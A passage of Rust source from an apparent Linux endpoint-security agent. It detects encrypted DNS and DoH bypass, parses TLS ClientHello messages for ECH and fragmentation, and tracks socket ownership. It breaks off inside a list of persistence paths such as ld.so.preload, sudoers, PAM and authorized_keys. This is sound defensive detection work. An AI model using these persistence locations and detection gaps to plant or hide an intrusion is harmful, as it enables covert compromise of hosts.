#![allow(dead_code)]
//! blind_spots.rs — Targeted closures for the technical blind spots identified
//! in the Warden v0.1.0-beta.2 production audit:
//!
//! 1. **Three-Role Socket Attribution Lifecycle (`SocketLifecycleTracker`)**:
//!    separates socket `creator`, logical `owner`, and latest `actor` per
//!    `socket_cookie`, flagging FD inheritance, cross-process `SCM_RIGHTS`
//!    sharing, and `Unknown` attribution states without unbounded memory.
//! 2. **Encrypted DNS (DoH / DoT / DoQ) & TLS ECH / Fragmentation Awareness
//!    (`classify_encrypted_dns`, `analyze_tls_client_hello_confidence`)**:
//!    detects TCP/UDP 853 (DoT/DoQ), well-known DoH endpoints on 443, RFC 9637
//!    Encrypted Client Hello (`0xfe0d` ECH extension), and truncated/fragmented
//!    ClientHello payloads with explicit `TlsParseConfidence`.
//! 3. **Persistence Gap Closers (`classify_rename_into_persistence`,
//!    `classify_symlink_enablement`, `inspect_persistence_content_safe`)**:
//!    covers atomic rename-into-path installs, systemd/rc.d symlink enablement,
//!    and strictly opt-in, 4 KiB-bounded, privacy-safe content pattern tagging
//!    (refusing all secret-bearing files like keys, PAM, sudoers, shadow).
//! 4. **Privilege & Permission Gap Closers (`analyze_mode_change`,
//!    `read_proc_no_new_privs`)**: detects `S_ISUID`/`S_ISGID` (`T1548.001`)
//!    mode escalations and reads `/proc/<pid>/status` `NoNewPrivs:` cleanly
//!    even on kernels where the `no_new_privs` bitfield is absent from BTF.
//! 5. **Disk-Backed Durable Outbox (`DurableSpool<T>`)**: atomic temp+rename
//!    persistence for Command ACKs and Network Telemetry Digests across both
//!    Cloud outages AND agent restarts, with explicit drop accounting.

use std::collections::{HashMap, VecDeque};
use std::path::{Path, PathBuf};

use serde::de::DeserializeOwned;
use serde::{Deserialize, Serialize};

use crate::detect::Severity;

// ============================================================================
// 1. THREE-ROLE SOCKET ATTRIBUTION LIFECYCLE
// ============================================================================

/// Hard cap on simultaneously tracked sockets so a hostile host cannot cause
/// unbounded heap growth.
pub const MAX_TRACKED_SOCKETS: usize = 4096;
/// Maximum distinct foreign actors recorded per shared socket.
const MAX_SHARED_ACTORS: usize = 8;

/// Process identity anchored by `(pid, starttime)` so PID reuse never merges
/// two unrelated processes.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AnchoredActor {
    pub pid: u32,
    pub starttime: Option<u64>,
    pub uid: u32,
    pub comm: String,
    pub cgroup: Option<String>,
}

impl AnchoredActor {
    pub fn same_process(&self, other: &Self) -> bool {
        self.pid == other.pid
            && match (self.starttime, other.starttime) {
                (Some(a), Some(b)) => a == b,
                _ => false,
            }
    }

    pub fn is_anchored(&self) -> bool {
        self.pid != 0 && self.starttime.is_some()
    }
}

/// Explicit confidence level for socket-to-process attribution.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AttributionConfidence {
    /// Creator, owner, and latest actor are the exact same anchored process.
    Exact,
    /// Latest actor is a direct child (`ppid == creator.pid`) — FD inheritance.
    Inherited,
    /// Distinct unrelated process operated on the same socket cookie
    /// (e.g. `SCM_RIGHTS` FD passing or shared listener socket).
    SharedOrTransferred,
    /// Socket cookie is zero or process identity is unanchored.
    Unknown,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SocketLifecycle {
    pub socket_cookie: u64,
    pub creator: AnchoredActor,
    pub owner: AnchoredActor,
    pub last_actor: AnchoredActor,
    pub confidence: AttributionConfidence,
    pub shared_actor_pids: Vec<u32>,
    pub operations: u64,
    pub last_seen_ns: u64,
}

#[derive(Debug, Default)]
pub struct SocketLifecycleTracker {
    sockets: HashMap<u64, SocketLifecycle>,
    order: VecDeque<u64>,
    pub evictions: u64,
    pub shared_socket_events: u64,
}

impl SocketLifecycleTracker {
    pub fn new() -> Self {
        Self::default()
    }

    /// Record a socket operation by `actor` (with optional `actor_ppid`) on
    /// `socket_cookie`. Returns the updated lifecycle view (or an explicit
    /// `Unknown` record when `socket_cookie == 0`).
    pub fn observe(
        &mut self,
        socket_cookie: u64,
        actor: AnchoredActor,
        actor_ppid: Option<u32>,
        ts_ns: u64,
    ) -> SocketLifecycle {
        if socket_cookie == 0 || !actor.is_anchored() {
            return SocketLifecycle {
                socket_cookie,
                creator: actor.clone(),
                owner: actor.clone(),
                last_actor: actor,
                confidence: AttributionConfidence::Unknown,
                shared_actor_pids: Vec::new(),
                operations: 1,
                last_seen_ns: ts_ns,
            };
        }

        if let Some(entry) = self.sockets.get_mut(&socket_cookie) {
            entry.operations = entry.operations.saturating_add(1);
            entry.last_seen_ns = ts_ns;

            // R29-T3-04: Preserve SharedOrTransferred and original owner once flagged,
            // and require chronological plausibility (child starttime >= parent starttime when known)
            // before accepting bare ppid inheritance.
            let is_plausible_child = |parent: &AnchoredActor| -> bool {
                actor_ppid == Some(parent.pid)
                    && match (parent.starttime, actor.starttime) {
                        (Some(ps), Some(cs)) => cs >= ps,
                        _ => true,
                    }
            };
            if entry.creator.same_process(&actor) {
                entry.last_actor = actor;
            } else if entry.confidence != AttributionConfidence::SharedOrTransferred
                && (is_plausible_child(&entry.creator) || is_plausible_child(&entry.owner))
            {
                if entry.confidence == AttributionConfidence::Exact {
                    entry.confidence = AttributionConfidence::Inherited;
                }
                entry.owner = actor.clone();
                entry.last_actor = actor;
            } else {
                entry.confidence = AttributionConfidence::SharedOrTransferred;
                self.shared_socket_events = self.shared_socket_events.saturating_add(1);
                if !entry.shared_actor_pids.contains(&actor.pid)
                    && entry.shared_actor_pids.len() < MAX_SHARED_ACTORS
                {
                    entry.shared_actor_pids.push(actor.pid);
                }
                entry.last_actor = actor;
            }
            return entry.clone();
        }

        while self.sockets.len() >= MAX_TRACKED_SOCKETS {
            if let Some(oldest) = self.order.pop_front() {
                self.sockets.remove(&oldest);
                self.evictions = self.evictions.saturating_add(1);
            } else {
                break;
            }
        }

        let record = SocketLifecycle {
            socket_cookie,
            creator: actor.clone(),
            owner: actor.clone(),
            last_actor: actor,
            confidence: AttributionConfidence::Exact,
            shared_actor_pids: Vec::new(),
            operations: 1,
            last_seen_ns: ts_ns,
        };
        self.order.push_back(socket_cookie);
        self.sockets.insert(socket_cookie, record.clone());
        record
    }

    pub fn len(&self) -> usize {
        self.sockets.len()
    }

    pub fn is_empty(&self) -> bool {
        self.sockets.is_empty()
    }
}

// ============================================================================
// 2. ENCRYPTED DNS (DoH / DoT / DoQ) & TLS ECH / FRAGMENTATION AWARENESS
// ============================================================================

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EncryptedDnsKind {
    /// RFC 7858 DNS-over-TLS (TCP/853 or ALPN `dot`).
    DnsOverTls,
    /// RFC 9250 DNS-over-QUIC (UDP/853, 784, 8853 or ALPN `doq`).
    DnsOverQuic,
    /// RFC 8484 DNS-over-HTTPS (TCP/UDP 443 to known DoH resolver IP or SNI).
    DnsOverHttps,
    /// RFC 9230 Oblivious DNS-over-HTTPS (ODoH relay/target).
    ObliviousDoH,
    /// DNSCrypt v2 encrypted DNS channel.
    DnsCrypt,
    /// Behavioral heuristic: process bypassed port-53 DNS and made repeated
    /// small TLS/443 exchanges to an unlisted host before dialing new IPs.
    SuspectedCustomDoHBypass,
}

const KNOWN_DOH_IPS: &[&str] = &[
    "1.1.1.1",
    "1.0.0.1",
    "2606:4700:4700::1111",
    "2606:4700:4700::1001",
    "8.8.8.8",
    "8.8.4.4",
    "2001:4860:4860::8888",
    "2001:4860:4860::8844",
    "9.9.9.9",
    "149.112.112.112",
    "2620:fe::fe",
    "2620:fe::9",
    "94.140.14.14",
    "94.140.15.15",
    "208.67.222.222",
    "208.67.220.220",
    "45.90.28.0",
    "45.90.30.0",
];

const KNOWN_DOH_SNI_SUFFIXES: &[&str] = &[
    "cloudflare-dns.com",
    "dns.google",
    "dns.quad9.net",
    "dns.nextdns.io",
    "dns.adguard-dns.com",
    "doh.opendns.com",
    "dns.mullvad.net",
    "mozilla.cloudflare-dns.com",
];

/// Detect encrypted DNS channels (DoT, DoQ, DoH) so DNS blind spots are
/// explicitly surfaced instead of silently missed.
fn canonicalize_dns_ip(dst_ip: &str) -> String {
    let trimmed = dst_ip.trim().trim_start_matches('[').trim_end_matches(']');
    if let Ok(ip) = trimmed.parse::<std::net::IpAddr>() {
        match ip {
            std::net::IpAddr::V4(v4) => v4.to_string(),
            std::net::IpAddr::V6(v6) => match v6.to_ipv4_mapped() {
                Some(v4) => v4.to_string(),
                None => v6.to_string(),
            },
        }
    } else {
        trimmed.to_string()
    }
}

fn canonicalize_dns_sni(sni: &str) -> String {
    sni.trim().trim_end_matches('.').to_ascii_lowercase()
}

pub fn classify_encrypted_dns(
    proto: &str,
    dst_ip: &str,
    dst_port: u16,
    sni: Option<&str>,
) -> Option<EncryptedDnsKind> {
    let p = proto.to_ascii_lowercase();
    if dst_port == 853 {
        if p == "tcp" {
            return Some(EncryptedDnsKind::DnsOverTls);
        }
        if p == "udp" {
            return Some(EncryptedDnsKind::DnsOverQuic);
        }
    }
    if dst_port == 443 && (p == "tcp" || p == "udp") {
        let ip_clean = canonicalize_dns_ip(dst_ip);
        if KNOWN_DOH_IPS.contains(&ip_clean.as_str()) {
            return Some(EncryptedDnsKind::DnsOverHttps);
        }
        if let Some(host) = sni.map(canonicalize_dns_sni).filter(|h| !h.is_empty()) {
            if KNOWN_DOH_SNI_SUFFIXES
                .iter()
                .any(|&sfx| host == sfx || host.ends_with(&format!(".{sfx}")))
            {
                return Some(EncryptedDnsKind::DnsOverHttps);
            }
        }
    }
    None
}

const KNOWN_ODOH_SNIS: &[&str] = &[
    "odoh.cloudflare-dns.com",
    "odoh.crypto.sx",
    "odoh.tiar.app",
    "odoh-target.",
    "odoh-relay.",
];

/// Deep encrypted-DNS classifier combining transport, port, resolver IP,
/// TLS SNI, TLS ALPN (`dot`, `doq`, `h2`, `h3`), and DNSCrypt port/payload cues.
pub fn classify_encrypted_dns_deep(
    proto: &str,
    dst_ip: &str,
    dst_port: u16,
    sni: Option<&str>,
    alpn_protocols: &[String],
    payload: Option<&[u8]>,
) -> Option<EncryptedDnsKind> {
    let p = proto.to_ascii_lowercase();
    if let Some(host) = sni.map(canonicalize_dns_sni).filter(|h| !h.is_empty()) {
        if KNOWN_ODOH_SNIS.iter().any(|&pat| host.contains(pat)) {
            return Some(EncryptedDnsKind::ObliviousDoH);
        }
    }
    if alpn_protocols.iter().any(|a| a.eq_ignore_ascii_case("dot")) {
        return Some(EncryptedDnsKind::DnsOverTls);
    }
    if alpn_protocols
        .iter()
        .any(|a| a.eq_ignore_ascii_case("doq") || a.to_ascii_lowercase().starts_with("doq-"))
    {
        return Some(EncryptedDnsKind::DnsOverQuic);
    }
    if p == "udp" && matches!(dst_port, 784 | 853 | 8853) {
        return Some(EncryptedDnsKind::DnsOverQuic);
    }
    if let Some(base) = classify_encrypted_dns(proto, dst_ip, dst_port, sni) {
        return Some(base);
    }
    // DNSCrypt v2: non-TLS UDP/TCP on 443/5353/8443/4433 with 8-byte client magic or known resolver port 5443/4433.
    if matches!(dst_port, 4433 | 5443 | 8443) {
        if let Some(buf) = payload {
            // DNSCrypt client query packets are >= 64 bytes and NOT TLS record 0x16 0x03.
            if buf.len() >= 64 && !(buf[0] == 0x16 && buf[1] == 0x03) {
                return Some(EncryptedDnsKind::DnsCrypt);
            }
        }
    }
    None
}

/// Rich TLS ClientHello metadata extracted from a single or reassembled handshake.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct TlsHandshakeInspection {
    pub confidence: TlsParseConfidence,
    pub sni: Option<String>,
    pub alpn_protocols: Vec<String>,
    pub ech_present: bool,
    pub post_quantum_kex: bool,
    pub cipher_suite_count: usize,
    pub extension_count: usize,
    pub record_total_len: usize,
}

/// Inspect a TLS ClientHello (single packet or reassembled stream) extracting
/// SNI (`0x0000`), ALPN (`0x0010`), ECH (`0xfe0d`/`0xfe0e`), and exact parse confidence.
pub fn inspect_tls_handshake(payload: &[u8]) -> TlsHandshakeInspection {
    let mut out = TlsHandshakeInspection {
        confidence: TlsParseConfidence::MalformedOrUnknown,
        sni: None,
        alpn_protocols: Vec::new(),
        ech_present: false,
        post_quantum_kex: false,
        cipher_suite_count: 0,
        extension_count: 0,
        record_total_len: 0,
    };
    if payload.len() < 5 || payload[0] != 0x16 || payload[1] != 0x03 {
        return out;
    }
    // W8-M18: Reassemble handshake bytes across multiple consecutive TLS
    // handshake records (0x16 0x03 ...) before parsing ClientHello so
    // record-split ClientHellos are neither blind nor prematurely marked Complete.
    const MAX_HS_BYTES: usize = 16 * 1024;
    let mut hs_buf: Vec<u8> = Vec::new();
    let mut off = 0usize;
    let mut record_truncated = false;
    while off + 5 <= payload.len() && payload[off] == 0x16 && payload[off + 1] == 0x03 {
        let rec_len = u16::from_be_bytes([payload[off + 3], payload[off + 4]]) as usize;
        let rec_end = off.saturating_add(5).saturating_add(rec_len);
        out.record_total_len = rec_end;
        let avail_end = rec_end.min(payload.len());
        let chunk = &payload[off + 5..avail_end];
        let take = chunk.len().min(MAX_HS_BYTES.saturating_sub(hs_buf.len()));
        hs_buf.extend_from_slice(&chunk[..take]);
        if rec_end > payload.len() {
            record_truncated = true;
            break;
        }
        off = rec_end;
        // Stop once we have the full declared Handshake message length.
        if hs_buf.len() >= 4 {
            let declared =
                ((hs_buf[1] as usize) << 16) | ((hs_buf[2] as usize) << 8) | (hs_buf[3] as usize);
            if hs_buf.len() >= declared.saturating_add(4) {
                break;
            }
        }
        if hs_buf.len() >= MAX_HS_BYTES {
            break;
        }
    }
    if hs_buf.len() < 4 || hs_buf[0] != 0x01 {
        out.confidence = if record_truncated {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::MalformedOrUnknown
        };
        return out;
    }
    let hs_declared_total =
        (((hs_buf[1] as usize) << 16) | ((hs_buf[2] as usize) << 8) | (hs_buf[3] as usize))
            .saturating_add(4);
    let hs_incomplete = record_truncated || hs_buf.len() < hs_declared_total;
    if hs_buf.len() < 38 {
        out.confidence = if hs_incomplete {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::MalformedOrUnknown
        };
        return out;
    }

    let mut pos = 4 + 2 + 32; // hs_hdr(4) + ver(2) + random(32)
    if pos >= hs_buf.len() {
        out.confidence = TlsParseConfidence::TruncatedOrFragmented;
        return out;
    }
    let sid_len = hs_buf[pos] as usize;
    pos += 1 + sid_len;
    if pos + 2 > hs_buf.len() {
        out.confidence = TlsParseConfidence::TruncatedOrFragmented;
        return out;
    }
    let cs_len = u16::from_be_bytes([hs_buf[pos], hs_buf[pos + 1]]) as usize;
    out.cipher_suite_count = cs_len / 2;
    pos += 2 + cs_len;
    if pos + 1 > hs_buf.len() {
        out.confidence = TlsParseConfidence::TruncatedOrFragmented;
        return out;
    }
    let comp_len = hs_buf[pos] as usize;
    pos += 1 + comp_len;
    if pos + 2 > hs_buf.len() {
        out.confidence = TlsParseConfidence::TruncatedOrFragmented;
        return out;
    }
    let ext_total = u16::from_be_bytes([hs_buf[pos], hs_buf[pos + 1]]) as usize;
    pos += 2;
    let ext_end = pos.saturating_add(ext_total).min(hs_buf.len());

    while pos + 4 <= ext_end {
        let ext_type = u16::from_be_bytes([hs_buf[pos], hs_buf[pos + 1]]);
        let ext_len = u16::from_be_bytes([hs_buf[pos + 2], hs_buf[pos + 3]]) as usize;
        pos += 4;
        if pos + ext_len > hs_buf.len() {
            break;
        }
        out.extension_count = out.extension_count.saturating_add(1);
        let body = &hs_buf[pos..pos + ext_len];
        match ext_type {
            0x000a if body.len() >= 2 => {
                // supported_groups: detect Post-Quantum hybrid KEX (X25519MLKEM768=0x11ec, X25519Kyber768=0x6399)
                let list_len = u16::from_be_bytes([body[0], body[1]]) as usize;
                let end = (2 + list_len).min(body.len());
                let mut gp = 2usize;
                while gp + 2 <= end {
                    let grp = u16::from_be_bytes([body[gp], body[gp + 1]]);
                    if grp == 0x11ec || grp == 0x6399 {
                        out.post_quantum_kex = true;
                    }
                    gp += 2;
                }
            }
            0x0000 if body.len() >= 5 && body[2] == 0x00 => {
                // Server Name Indication (SNI)
                let name_len = u16::from_be_bytes([body[3], body[4]]) as usize;
                if 5 + name_len <= body.len() {
                    if let Ok(name) = std::str::from_utf8(&body[5..5 + name_len]) {
                        if !name.is_empty() {
                            out.sni = Some(name.to_ascii_lowercase());
                        }
                    }
                }
            }
            0x0010 if body.len() >= 2 => {
                // Application-Layer Protocol Negotiation (ALPN)
                let list_len = u16::from_be_bytes([body[0], body[1]]) as usize;
                let mut p = 2usize;
                let end = (2 + list_len).min(body.len());
                while p < end && out.alpn_protocols.len() < 8 {
                    let plen = body[p] as usize;
                    p += 1;
                    if plen == 0 || p + plen > end {
                        break;
                    }
                    if let Ok(proto_s) = std::str::from_utf8(&body[p..p + plen]) {
                        out.alpn_protocols.push(proto_s.to_string());
                    }
                    p += plen;
                }
            }
            TLS_EXT_ENCRYPTED_CLIENT_HELLO | 0xfe0e => {
                out.ech_present = true;
            }
            _ => {}
        }
        pos += ext_len;
    }

    out.confidence = if out.ech_present {
        TlsParseConfidence::EncryptedClientHelloEch
    } else if hs_incomplete {
        TlsParseConfidence::TruncatedOrFragmented
    } else {
        TlsParseConfidence::Complete
    };
    out
}

// ============================================================================
// 2b. BOUNDED STATEFUL FRAGMENTED TLS/QUIC FLOW REASSEMBLER
// ============================================================================

const MAX_REASSEMBLY_FLOWS: usize = 512;
const MAX_REASSEMBLY_BYTES: usize = 4096;
const REASSEMBLY_TTL_NS: u64 = 5_000_000_000;

#[derive(Debug, Clone, Hash, PartialEq, Eq)]
struct ReassemblyKey {
    socket_cookie: u64,
    peer_ip: String,
    dport: u16,
    proto: u8,
}

#[derive(Debug, Clone)]
struct ReassemblyEntry {
    buf: Vec<u8>,
    last_ts_ns: u64,
    fragments: u32,
}

/// Bounded per-flow handshake reassembler for fragmented/truncated TLS ClientHello
/// and QUIC Initial streams. Strictly capped in flow count, byte length, and TTL
/// to prevent memory exhaustion DoS.
#[derive(Debug, Default)]
pub struct FlowReassembler {
    flows: HashMap<ReassemblyKey, ReassemblyEntry>,
    order: VecDeque<ReassemblyKey>,
}

impl FlowReassembler {
    pub fn new() -> Self {
        Self::default()
    }

    /// Ingest one wire-tap payload chunk for a flow and return `(buffer, fragments_merged)`.
    pub fn ingest(
        &mut self,
        socket_cookie: u64,
        peer_ip: &str,
        dport: u16,
        proto: u8,
        chunk: &[u8],
        ts_ns: u64,
    ) -> (Vec<u8>, u32) {
        if chunk.is_empty() {
            return (Vec::new(), 0);
        }
        let key = ReassemblyKey {
            socket_cookie,
            peer_ip: peer_ip.to_string(),
            dport,
            proto,
        };
        // Evict stale entry if TTL elapsed (WRD-13: also remove from `self.order`
        // so repeated TTL expirations cannot leak `VecDeque` entries unboundedly).
        if let Some(existing) = self.flows.get(&key) {
            if ts_ns.saturating_sub(existing.last_ts_ns) > REASSEMBLY_TTL_NS {
                self.flows.remove(&key);
                self.order.retain(|k| k != &key);
            }
        }
        if !self.flows.contains_key(&key) {
            while self.flows.len() >= MAX_REASSEMBLY_FLOWS {
                if let Some(old) = self.order.pop_front() {
                    self.flows.remove(&old);
                } else {
                    break;
                }
            }
            self.order.push_back(key.clone());
            let take = chunk.len().min(MAX_REASSEMBLY_BYTES);
            self.flows.insert(
                key.clone(),
                ReassemblyEntry {
                    buf: chunk[..take].to_vec(),
                    last_ts_ns: ts_ns,
                    fragments: 1,
                },
            );
        } else if let Some(entry) = self.flows.get_mut(&key) {
            let avail = MAX_REASSEMBLY_BYTES.saturating_sub(entry.buf.len());
            if avail > 0 {
                let take = chunk.len().min(avail);
                entry.buf.extend_from_slice(&chunk[..take]);
                entry.fragments = entry.fragments.saturating_add(1);
            }
            entry.last_ts_ns = ts_ns;
        }
        if let Some(e) = self.flows.get(&key) {
            (e.buf.clone(), e.fragments)
        } else {
            (chunk[..chunk.len().min(MAX_REASSEMBLY_BYTES)].to_vec(), 1)
        }
    }

    pub fn len(&self) -> usize {
        self.flows.len()
    }

    pub fn is_empty(&self) -> bool {
        self.flows.is_empty()
    }
}

/// Behavioral detector for custom/unlisted DoH/DoQ/DoT servers (e.g. private
/// HTTPS resolvers on arbitrary domains/IPs) that bypass system port-53 DNS.
/// Explicitly labeled as a behavioral heuristic (`SuspectedCustomDoHBypass`).
///
/// RASA-076: Port-53 exemption records `(starttime, last_seen_ts)` with 1-hour
/// expiry and `on_exit` cleanup so PID reuse cannot inherit permanent exemption.
#[derive(Debug, Default)]
pub struct BehavioralEncryptedDnsDetector {
    saw_port53_pids: HashMap<u32, (Option<u64>, u64)>,
    small_443_bursts: HashMap<(u32, String), (Option<u64>, u32)>,
}

const PORT53_EXEMPT_TTL_NS: u64 = 3_600 * 1_000_000_000;

impl BehavioralEncryptedDnsDetector {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn record_port53(&mut self, pid: u32, ts_ns: u64) {
        self.record_port53_anchored(pid, None, ts_ns);
    }

    pub fn record_port53_anchored(&mut self, pid: u32, starttime: Option<u64>, ts_ns: u64) {
        if ts_ns > 0 {
            self.saw_port53_pids
                .retain(|_, (_, last)| ts_ns.saturating_sub(*last) <= PORT53_EXEMPT_TTL_NS);
        }
        // R29-T3-01: Evict oldest entry instead of wiping the entire table.
        if !self.saw_port53_pids.contains_key(&pid) && self.saw_port53_pids.len() >= 1024 {
            if let Some(oldest_pid) = self
                .saw_port53_pids
                .iter()
                .min_by_key(|(_, (_, ts))| *ts)
                .map(|(&p, _)| p)
            {
                self.saw_port53_pids.remove(&oldest_pid);
            }
        }
        self.saw_port53_pids.insert(pid, (starttime, ts_ns));
    }

    pub fn on_exit(&mut self, pid: u32) {
        self.saw_port53_pids.remove(&pid);
        self.small_443_bursts.retain(|(p, _), _| *p != pid);
    }

    /// R41-T2-09: Starttime-anchored exit cleanup so a delayed exit from an
    /// earlier process reusing `pid` cannot wipe a newer process's state.
    pub fn on_exit_anchored(&mut self, pid: u32, starttime: Option<u64>) {
        if let Some((stored_st, _)) = self.saw_port53_pids.get(&pid) {
            let matches = match (stored_st, starttime) {
                (Some(a), Some(b)) => *a == b,
                (None, None) => true,
                _ => false,
            };
            if matches {
                self.saw_port53_pids.remove(&pid);
            }
        }
        self.small_443_bursts.retain(|(p, _), entry| {
            if *p != pid {
                return true;
            }
            let matches = match (entry.0, starttime) {
                (Some(a), Some(b)) => a == b,
                (None, None) => true,
                _ => false,
            };
            !matches
        });
    }

    /// Observe a small TLS/QUIC exchange on port 443. If this PID has NOT used
    /// port-53 DNS and repeatedly sends >= 4 small (< 1400B) bursts to the same
    /// unlisted 443 peer, flag `SuspectedCustomDoHBypass`.
    pub fn observe_small_443_exchange(
        &mut self,
        pid: u32,
        peer_ip: &str,
        dport: u16,
        payload_len: usize,
    ) -> Option<EncryptedDnsKind> {
        self.observe_small_443_exchange_anchored(pid, None, peer_ip, dport, payload_len, 0)
    }

    pub fn observe_small_443_exchange_anchored(
        &mut self,
        pid: u32,
        starttime: Option<u64>,
        peer_ip: &str,
        dport: u16,
        payload_len: usize,
        now_ns: u64,
    ) -> Option<EncryptedDnsKind> {
        if pid == 0 || dport != 443 || payload_len == 0 || payload_len > 1400 {
            return None;
        }
        if let Some(&(rec_st, rec_ts)) = self.saw_port53_pids.get(&pid) {
            let not_expired =
                now_ns == 0 || rec_ts == 0 || now_ns.saturating_sub(rec_ts) <= PORT53_EXEMPT_TTL_NS;
            // R29-T3-01: Require strict anchored equality when either side has a
            // starttime so PID reuse never inherits a prior process's port-53 exemption.
            let same_proc = match (rec_st, starttime) {
                (Some(a), Some(b)) => a == b,
                (None, None) => true,
                _ => false,
            };
            if not_expired && same_proc {
                return None;
            }
            self.saw_port53_pids.remove(&pid);
        }
        // R29-T3-01: Evict lowest-count entry instead of globally wiping all
        // active DoH burst counters across the host.
        let burst_key = (pid, peer_ip.to_string());
        if !self.small_443_bursts.contains_key(&burst_key) && self.small_443_bursts.len() >= 1024 {
            if let Some(victim) = self
                .small_443_bursts
                .iter()
                .min_by_key(|(_, &(_, c))| c)
                .map(|(k, _)| k.clone())
            {
                self.small_443_bursts.remove(&victim);
            }
        }
        let entry = self
            .small_443_bursts
            .entry((pid, peer_ip.to_string()))
            .or_insert((starttime, 0));
        if entry.0 != starttime {
            *entry = (starttime, 0);
        }
        entry.1 = entry.1.saturating_add(1);
        if entry.1 == 4 {
            Some(EncryptedDnsKind::SuspectedCustomDoHBypass)
        } else {
            None
        }
    }
}

/// Explicit parse confidence for bounded TLS ClientHello wire samples.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TlsParseConfidence {
    /// Complete ClientHello fit inside the wire tap sample; SNI visibility is exact.
    Complete,
    /// ClientHello carries RFC 9637 Encrypted Client Hello (`0xfe0d`); outer SNI
    /// does not reveal the true inner destination.
    EncryptedClientHelloEch,
    /// TLS record or handshake length exceeded the bounded wire sample (e.g. > 384B
    /// or fragmented across TCP segments); missing SNI must NOT be treated as absent.
    TruncatedOrFragmented,
    /// Payload is not a valid TLS ClientHello record.
    MalformedOrUnknown,
}

/// TLS Extension type for Encrypted Client Hello (RFC 9637 / draft-ietf-tls-esni).
const TLS_EXT_ENCRYPTED_CLIENT_HELLO: u16 = 0xfe0d;

/// Inspect a bounded TLS ClientHello sample and report exact parse confidence,
/// detecting both ECH (`0xfe0d`) and wire-tap truncation/fragmentation.
pub fn analyze_tls_client_hello_confidence(payload: &[u8]) -> TlsParseConfidence {
    // TLS record header: type(1)=0x16, version(2), record_len(2), handshake_type(1)=0x01
    if payload.len() < 9 || payload[0] != 0x16 || payload[5] != 0x01 {
        return TlsParseConfidence::MalformedOrUnknown;
    }
    let record_len = u16::from_be_bytes([payload[3], payload[4]]) as usize;
    let hs_len =
        ((payload[6] as usize) << 16) | ((payload[7] as usize) << 8) | (payload[8] as usize);
    let truncated = (5 + record_len) > payload.len() || (9 + hs_len) > payload.len();

    // Walk ClientHello header: 9 + legacy_version(2) + random(32) = 43
    let mut pos = 43usize;
    if pos >= payload.len() {
        return if truncated {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::MalformedOrUnknown
        };
    }
    // Session ID
    let sid_len = payload[pos] as usize;
    pos = pos.saturating_add(1 + sid_len);
    if pos + 2 > payload.len() {
        return if truncated {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::MalformedOrUnknown
        };
    }
    // Cipher suites
    let cs_len = u16::from_be_bytes([payload[pos], payload[pos + 1]]) as usize;
    pos = pos.saturating_add(2 + cs_len);
    if pos >= payload.len() {
        return if truncated {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::MalformedOrUnknown
        };
    }
    // Compression methods
    let comp_len = payload[pos] as usize;
    pos = pos.saturating_add(1 + comp_len);
    if pos + 2 > payload.len() {
        return if truncated {
            TlsParseConfidence::TruncatedOrFragmented
        } else {
            TlsParseConfidence::Complete
        };
    }
    // Extensions length
    let ext_total = u16::from_be_bytes([payload[pos], payload[pos + 1]]) as usize;
    pos += 2;
    let ext_end = pos.saturating_add(ext_total).min(payload.len());

    while pos + 4 <= ext_end {
        let ext_type = u16::from_be_bytes([payload[pos], payload[pos + 1]]);
        let ext_len = u16::from_be_bytes([payload[pos + 2], payload[pos + 3]]) as usize;
        pos += 4;
        if ext_type == TLS_EXT_ENCRYPTED_CLIENT_HELLO {
            return TlsParseConfidence::EncryptedClientHelloEch;
        }
        if pos.saturating_add(ext_len) > ext_end {
            return TlsParseConfidence::TruncatedOrFragmented;
        }
        pos += ext_len;
    }

    if truncated {
        TlsParseConfidence::TruncatedOrFragmented
    } else {
        TlsParseConfidence::Complete
    }
}

// ============================================================================
// 3. PERSISTENCE GAP CLOSERS (RENAME-INTO-PATH, SYMLINK, PRIVACY-SAFE CONTENT)
// ============================================================================

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PersistenceBlindSpotFinding {
    pub kind: &'static str,
    pub mitre: &'static str,
    pub severity: Severity,
    pub summary: String,
    pub matched_tags: Vec<&'static str>,
}

const STAGING_PREFIXES: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

/// True when a (possibly truncation-limited) rename destination names a
/// persistence directory. Bare `contains()` matched `/srv/etc/cron.d/x`, whose
/// literal path merely *contains* "/etc/cron"; anchoring directory prefixes at
/// a component boundary keeps `/etc/cron.d/x` and drops that alias. The
/// `.wants` / user-unit forms are matched as suffixes because a path deeper
/// than four components loses its leading directories to the BPF ladder.
fn rename_targets_persistence(path: &str) -> bool {
    // R41-T2-05: Canonicalize lexically before matching persistence prefixes.
    let canon = crate::detect::canonicalize_lexical_path(path);
    let path = canon.as_str();
    const PREFIXES: &[&str] = &[
        "/etc/systemd/system/",
        "/usr/lib/systemd/system/",
        "/lib/systemd/system/",
        "/systemd/system/",
        "/etc/systemd/system-generators/",
        "/usr/lib/systemd/system-generators/",
        "/etc/systemd/user-generators/",
        "/usr/lib/systemd/user-generators/",
        "/etc/cron",
        "/var/spool/cron",
        "/var/spool/at",
        "/etc/init.d/",
        "/etc/rc",
        "/etc/profile",
        "/etc/sudoers",
        "/etc/ld.so.preload",
        "/etc/pam.d/",
        "/etc/udev/rules.d/",
        "/etc/modprobe.d/",
        "/lib/modprobe.d/",
    ];
    const SUFFIXES: &[&str] = &[
        "/autostart/",
        "/.config/systemd/user/",
        "/.ssh/authorized_keys",
        "/.git/hooks/",
        "/cron/crontabs/",
        ".timer.d/",
        ".socket.d/",
        ".path.d/",
        "/.bashrc",
        "/.profile",
        "/.bash_profile",
        "/.zshrc",
